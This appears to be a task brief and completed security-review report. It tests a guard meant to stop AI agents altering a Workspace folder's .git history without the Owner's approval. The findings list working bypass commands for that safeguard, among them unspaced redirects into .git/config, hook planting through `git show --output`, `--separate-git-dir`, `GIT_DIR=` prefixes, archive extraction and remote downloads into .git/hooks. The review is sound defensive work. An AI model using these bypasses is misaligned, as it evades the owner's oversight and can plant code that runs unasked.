# 009: security review of 007, the guard on a folder's hidden history

You are a worker. Your rules are `.claude/agents/reviewer.md` and "Rules for every thread" in `CLAUDE.md`. This file is the whole job. You review; you change no code.

- **Tier:** 3. The guard and Approval
- **Way of working:** turn-based
- **Runs on:** Sonnet 5.5 (`claude-sonnet-5-5`), high effort, local, its own worktree. The work was built by Opus 5.5
- **Base:** your worktree starts at `origin/main`; fetch nothing. The work is on the local branch `room/007-guard-the-folder-s-history-builder-o-6uyg`, commits `4ff9d83555` and `d3916561a7`, against `60f4c9b635`
- **Approach first:** no

## Goal

Find what is wrong in brief 007's code before it reaches `main`: any way an Agent can still change a Workspace folder's hidden `.git` (its settings, hooks, or a copy's `.git` file) without the Owner's Approval, by a file tool or a terminal command the guard reads; and anything ordinary that is now wrongly held.

## Read first

- `docs/process/briefs/007-guard-the-folders-history.md`: the brief, its threat note, its approach and its report (its list of known gaps)
- `docs/process/briefs/006-review-history-of-a-folder.md`, "Report": why this rule exists
- The diff: `git diff 60f4c9b635 d3916561a7 -- joybot-engine`
- `joybot-engine/addon/joybot/folder.py`, whole, and how `guard.py` calls it (`_outside_workspace`, from line 538)
- `joybot-engine/tests/test_folder_history.py`

## In scope

Reading, and running the code and its tests on temporary folders you make. You are read-only: you commit nothing. Your report is your final message; the orchestrator copies it under "Report".

## Not in scope

Every file. No fix: describe each finding with file, line, what goes wrong, and how it could be shown. Never run anything on a folder you did not make for the review.

## Constraints

Check by name: spellings of `.git` on Windows (capitals, trailing dots and spaces, short names, alternate data streams, `\?\` paths, forward and back slashes), `..` and links and junctions, a `.git` that is a file, a command run through another program (`cmd /c`, `powershell -c`, `bash -c`, `pwsh -Command`) and whether the existing folder rule unwraps these, `git -C`, `git --git-dir`, `GIT_DIR=`, `git config` in every writing form and `--file`, `git clone/init --template/--config`, `git submodule`, redirection forms (`>`, `>>`, `2>`, `Out-File`, `Set-Content`, `Add-Content`, `tee`), copy and move programs, archive tools that extract (`tar -x`, `Expand-Archive`), the card's words, and what happens where nobody can be asked. Also: ordinary work that is now wrongly held (`.gitignore`, `.github/`, reading `.git`, `git commit`, `git status`).

Set up first, in PowerShell, from your worktree's root: `. $env:TEMP\joyfillia-worker-env.ps1`, then `. .\activate.ps1`. Never print the first file's contents. The add-on's tests need no `pnpm install`. Another worker runs tests on this computer: run only `test_history.py` and your own trials.

## Skills to load

`security-review`

## Done when

"Report" lists every finding with a severity (must fix before `main`, should fix, note), file and line, and a way to show it; or says plainly that none was found for a heading of "Constraints", heading by heading.

## Stop and report if

- the same error comes a second time
- something outside the scope must be touched
- a secret or a permission is needed

## Report

### Review of brief 007 (commits `4ff9d83555`, `d3916561a7`), Tier 3

**Verdict:** 007 does not stop an Agent from changing a Workspace folder's `.git`. Several one-line ways around work, and most are not in the builder's "known not caught" list. Ten of the trials below were run on temporary folders. The earlier findings ran `folder.outside()` from `folder.py` at `d3916561a7`. The three git behaviours were run with real git 2.54 on a temp repo.

#### What I checked and ran

- **Scope:** the branch changes only the brief, `VERSION`, `folder.py` and the new `test_folder_history.py`. `guard.py` and `outside.py` are untouched, and nothing in the engine's folders moved.
- **Weakened checks:** none. No existing test changed and no skip or xfail was added. The "Done when" text is unchanged.
- **Done when 2:** the engine-untouched diff is empty. `git diff --stat v0.23.1 -- agent gateway … ":(top,glob)*.py"` printed nothing in my tree. The branch's own stat lists only the four files above.
- **Done when 1:** not run, as ordered, because another worker is using the machine. The builder reports 1581 passed. I ran only `test_history.py`, in a `git archive` copy of `d3916561a7` (I did not check the branch out). Result: 48 passed, 2 skipped.
- **Trials:** about 450 inputs through `folder.outside()`. A fuzz of 20,000 random inputs raised no exception, so I found no input that makes the guard fail open.
- **Tests:** each threat-note line has a test. Not exercised: the tests contain no case for any finding below.

#### Findings (most serious first)

##### F1. Must fix: a redirect with no space before the arrow is not read

- **Where:** `folder.py:144-145` (`_REDIRECT`), `folder.py:247-251`. Same code as the pre-007 folder rule.
- **What goes wrong:** the command splitter does not split at `>`. `x>.git/config` is therefore one word, and `_REDIRECT.sub` only strips a leading arrow.
- **Shown by:**
  - FREE: `echo x>.git/config`, `echo x>>.git/config`, `echo "x">.git/config`, `type evil>.git\hooks\pre-commit`, `echo x >| .git/config`, `echo x >&.git/config`.
  - HELD: `echo x > .git/config`, `echo x >.git/config`, `2>.git/config`.
- **Why it matters:** this is the most natural spelling of the brief's own threat-note example, `echo ... > .git/config`. The brief fails here: "a terminal command the guard already reads".
- **Sure:** certain.

##### F2. Must fix: git commands that write `.git` or git's settings without naming `.git`

All of these returned FREE and are not in the report's gap list. I confirmed the mechanism with real git:

- **`git init --separate-git-dir=.hist .`**
  - Git moved the whole history to `.hist`, and `.git` became a file reading `gitdir: …/.hist`.
  - Afterwards `echo x > .hist/hooks/pre-commit` and `.hist/config` are FREE, because `in_history` knows only `.git`.
  - This one command defeats the whole name rule. `git clone --separate-git-dir` is also free.
- **`git show --output=.git/hooks/pre-commit HEAD:evil.sh`**
  - Git wrote the blob's exact bytes to the path.
  - The chain `echo … > evil.sh`, `git add`, `git commit`, `git show --output=…` is free end to end.
- **`git checkout-index -f --prefix=.git/hooks/ -- pre-commit`**
  - It planted `pre-commit` in the hooks folder.
- **Not run, same hole by reading:** `git --work-tree=.git/hooks checkout …`, `git archive -o`, `git diff --output=`, `git format-patch -o`. The same code path reads none of them.
- **Fix idea:** hold git's path-valued options (`--output`, `--prefix`, `--work-tree`, `--separate-git-dir`, `-o`) whose value is in the history. Also hold a history that is moved or re-pointed.
- **Sure:** certain for the first three.

##### F3. Must fix: `GIT_DIR=` and other prefixes hide `git`

- **Where:** `folder.py:293` (`_git_settings` tests only the first word).
- **Shown by:** all FREE.
  - `GIT_DIR=.git git config core.x y`
  - `GIT_CONFIG_GLOBAL=.git/config git config --global core.x y`
  - `env GIT_DIR=.git git config …`
  - `sudo git …`, `command git …`, `time git …`, `nohup git …`, `xargs git …`
  - `start-process git -ArgumentList 'config …'`
  - `wsl git config …`
- **Brief:** `GIT_DIR=` is named in "Constraints", so this fails that line.
- **Sure:** certain.

##### F4. Must fix: archives extracted into the folder, `Expand-Archive`, `7z` and friends

- **Where:** `_CHANGERS`, `folder.py:136`.
- **What goes wrong:** the archive's own entry names, such as `.git/hooks/pre-commit`, are never seen. These are all FREE:
  - `tar -xf evil.tar`, `tar xf x.tar -C .`, `unzip evil.zip -d .`
  - `Expand-Archive evil.zip -DestinationPath .`
  - `7z x evil.7z -o.`
  - `robocopy tpl . /E /MIR`, `cp -r tpl/. .`, `xcopy /E tpl .\`
- **Also free:** `Expand-Archive … -DestinationPath .git/hooks`, `7z x -o.git/hooks` (these two are not in `_CHANGERS`; `tar -C .git` and `unzip -d .git/hooks` are held).
- **Brief:** "archive tools that extract (`tar -x`, `Expand-Archive`)" is named in "Constraints".
- **Sure on the mechanism, likely on the exploit:** I did not build an archive. It would be made by `git archive --prefix=.git/hooks/ -o evil.zip HEAD:x`, which F2 shows is free, or by a download.

##### F5. Should fix: a command inside another program's quotes is not unwrapped

- **Where:** `folder.py:242-247`.
- **Shown by:** FREE for `powershell -Command Set-Content .git/config x` (quoted or not), `powershell -c "…"`, `pwsh -Command "…"`, `bash -c 'echo x > .git/config'`, `sh -c`, `cmd /c "copy evil .git\hooks\pre-commit"`, `cmd /c mklink /J lnk .git`.
- **Why it matters:** `cmd /c echo x > .git\config` is held, but only because the arrow lands in the outer word list. The brief asks whether the existing rule unwraps these, and it does not. The builder lists this as known.
- **Why not "must":** it is a disclosed limit that predates 007.
- **Sure:** certain.

##### F6. Should fix: a parenthesised path breaks the reading

- **Where:** `_SEPARATORS = ";\n|&()`"`, `folder.py:144`.
- **Shown by:** FREE for `Set-Content (".git/config") x`, `Set-Content -Path (".git/config") -Value x`, `cp evil (".git/hooks/pre-commit")`, `echo x | Out-File (".git/config")`.
- **Why:** `(` splits the command, so the path becomes a command of its own.
- **Sure:** certain.

##### F7. Should fix: programs outside `_CHANGERS` that are given a path

- **Where:** `folder.py:136`.
- **Shown by:** FREE for `curl -o .git/hooks/pre-commit URL`, `wget -O …`, `Invoke-WebRequest -OutFile …`, `iwr -OutFile …`, `Tee-Object …`, `perl -pi -e … .git/config`, `awk -i inplace`, `Export-Csv`, `Set-Item`, `certutil -urlcache -f URL .git/hooks/x`.
- **Why `dd` is free:** `dd of=.git/config` is free because only `-`-prefixed words are split at `=`.
- **Sure:** certain.

##### F8. Should fix: a command that is also a send never reaches the history check

- **Where:** `guard.py:618`: `held = _outside_workspace(...) if send is None else None`.
- **What goes wrong:** a terminal call that `classify` calls a send (a POST or data-carrying `curl`, for example) skips the folder and history check. The Owner sees only the web card.
- **Example:** `echo x > .git/config; curl -X POST https://h -d a` writes `.git/config` after an approval that names only the web host.
- **Sure:** likely. Read from the code; I did not run the guard.

##### F9. Should fix: `process_manage` is not read by the folder rule

- **Where:** `guard.py:546`. The tool name is checked against `WRITERS` and `"terminal"` only.
- **What goes wrong:** text typed into an already-running shell (`process_manage` with `action=write`) is classified for sends but not held for folder or history.
- **Shown by:** start a background shell, then write `echo x > .git/config\n` into it.
- **Note:** this is old, but 007 inherits it.
- **Sure:** likely.

##### F10. Should fix: ordinary backup and copy commands are wrongly held

- **Where:** `folder.py:234-254`, `259-272`.
- **Shown by:** HELD with a "hidden history" card for:
  - `tar -czf backup.tgz --exclude=.git .`
  - `rsync -av --exclude .git site/ site2/`
  - `robocopy site site2 /E /XD .git`
  - `cp .git/config site/copy.txt` (copying out of `.git`)
  - `rm -rf .[a-z]*` and `rm -rf ./.*`
  - `git config user.name X`, `git config user.email Y` and `git config pull.rebase false`. An Agent needs these before its first commit.
- **Free, as the builder reports:** `.gitignore`, `.gitattributes`, `.github/`, reading `.git`, `git commit`, `git status` and `git add`.
- **Note on `cd .git`:** `cd .git && ls` is held, which the builder calls over-held. That is acceptable.
- **Sure:** certain.

##### F11. Note: the card words are wrong in places

- **Where:** `outside.py:24`, `763`; `folder.py:113-127`.
- **Headline:** it still reads "JoyBot: outside the Workspace's folder", which does not say what it is. The brief wanted "An Agent wants to change the hidden history of this folder".
- **Wrong sentences:** `git config --global …` produces "hidden history of this folder: C:\Users\WD\.gitconfig", and `--system` produces "…: git's settings for every user of this PC".
- **Why held at all:** the `--global`/`--system` hold was not in the brief, but it is defensible.
- **Wrongly worded outside-the-folder card:** `\\?\C:\…\Cakes\.git\config` (and `//?/…`) is held, but as "outside", not as history, because `inside()` does not see through the prefix.
- **The builder lists this as a disclosed gap.** The guard's later "declined or ran out" notes still say "outside the Workspace's folder".
- **Sure:** certain.

##### F12. Note: version collision

- `VERSION` was 54 on `main` and on the branch's base. The builder set 56, and merging 005 will conflict on that line. The builder reported this.
- **Not part of the brief's checks:** `[.]git/config` is FREE (bracket glob); I only noted it.

#### "Constraints", heading by heading

| Heading | Result |
|---|---|
| Spellings of `.git` | None found. Capitals, trailing dots and spaces, `GIT~1`, `::$INDEX_ALLOCATION`, mixed slashes, `.g*` and `.gi?` are all held. `\\?\` is held as outside, not as history (F11). |
| `..`, links, junctions | None found. Junctions and symlinks followed through `realpath` are held, including a junction back to the folder. Hard links to `.git/config` were not tested (the trial script crashed before that block). |
| A `.git` that is a file | None found: a `.git` file at any depth is held. |
| A command through another program | Found: F5, F6. |
| `git -C`, `--git-dir`, `GIT_DIR=` | `-C` and `--git-dir` are held for `git config`. `GIT_DIR=` is free (F3), and so is `--separate-git-dir` (F2). |
| `git config` in every writing form and `--file` | None found. Every writing form I tried is held; `--file` and `-f` are held. Exceptions: the prefixes (F3) and the over-held ordinary forms (F10). |
| `git clone/init --template/--config`, `git submodule` | `--template`, `-c` and `--config` are held. `--separate-git-dir` is free (F2). Plain `git submodule add`, `git remote add` and `git worktree add` are free; they write `.git/config` but set no code-running key. I note them only. |
| Redirection and `Out-File`, `Set-Content`, `Add-Content`, `tee` | Found: F1, F6, F7 (`Tee-Object`). The spaced forms are held. |
| Copy and move programs | Found: F4 (copy into the folder root). `cp`, `mv`, `xcopy` and `robocopy` with `.git` named are held. |
| Archive tools that extract | Found: F4. |
| The card's words | Found: F11. |
| Where nobody can be asked | None found. Checked by reading `guard.py:645-668` (a Task, unattended and Approvals off are refused with the history text). I did not run the guard, so this rests on the code and the builder's tests. |
| Ordinary work wrongly held | Found: F10. |

## Verification

21 November 2026, orchestrator. Reproduced through `folder.outside()` at `d3916561a7` with the test Python: `echo x > .git/config` HELD; `echo x>.git/config` FREE (F1); `GIT_DIR=.git git config core.hooksPath h` FREE (F3); `git show --output=.git/hooks/pre-commit HEAD:e.sh` FREE (F2); `git config user.name X` HELD (F10). The review stands. 007 sent back once with F1 to F3 and F5 to F11; F4 becomes a written limit, answered by a check of the history itself (ledger, 21 November 2026).
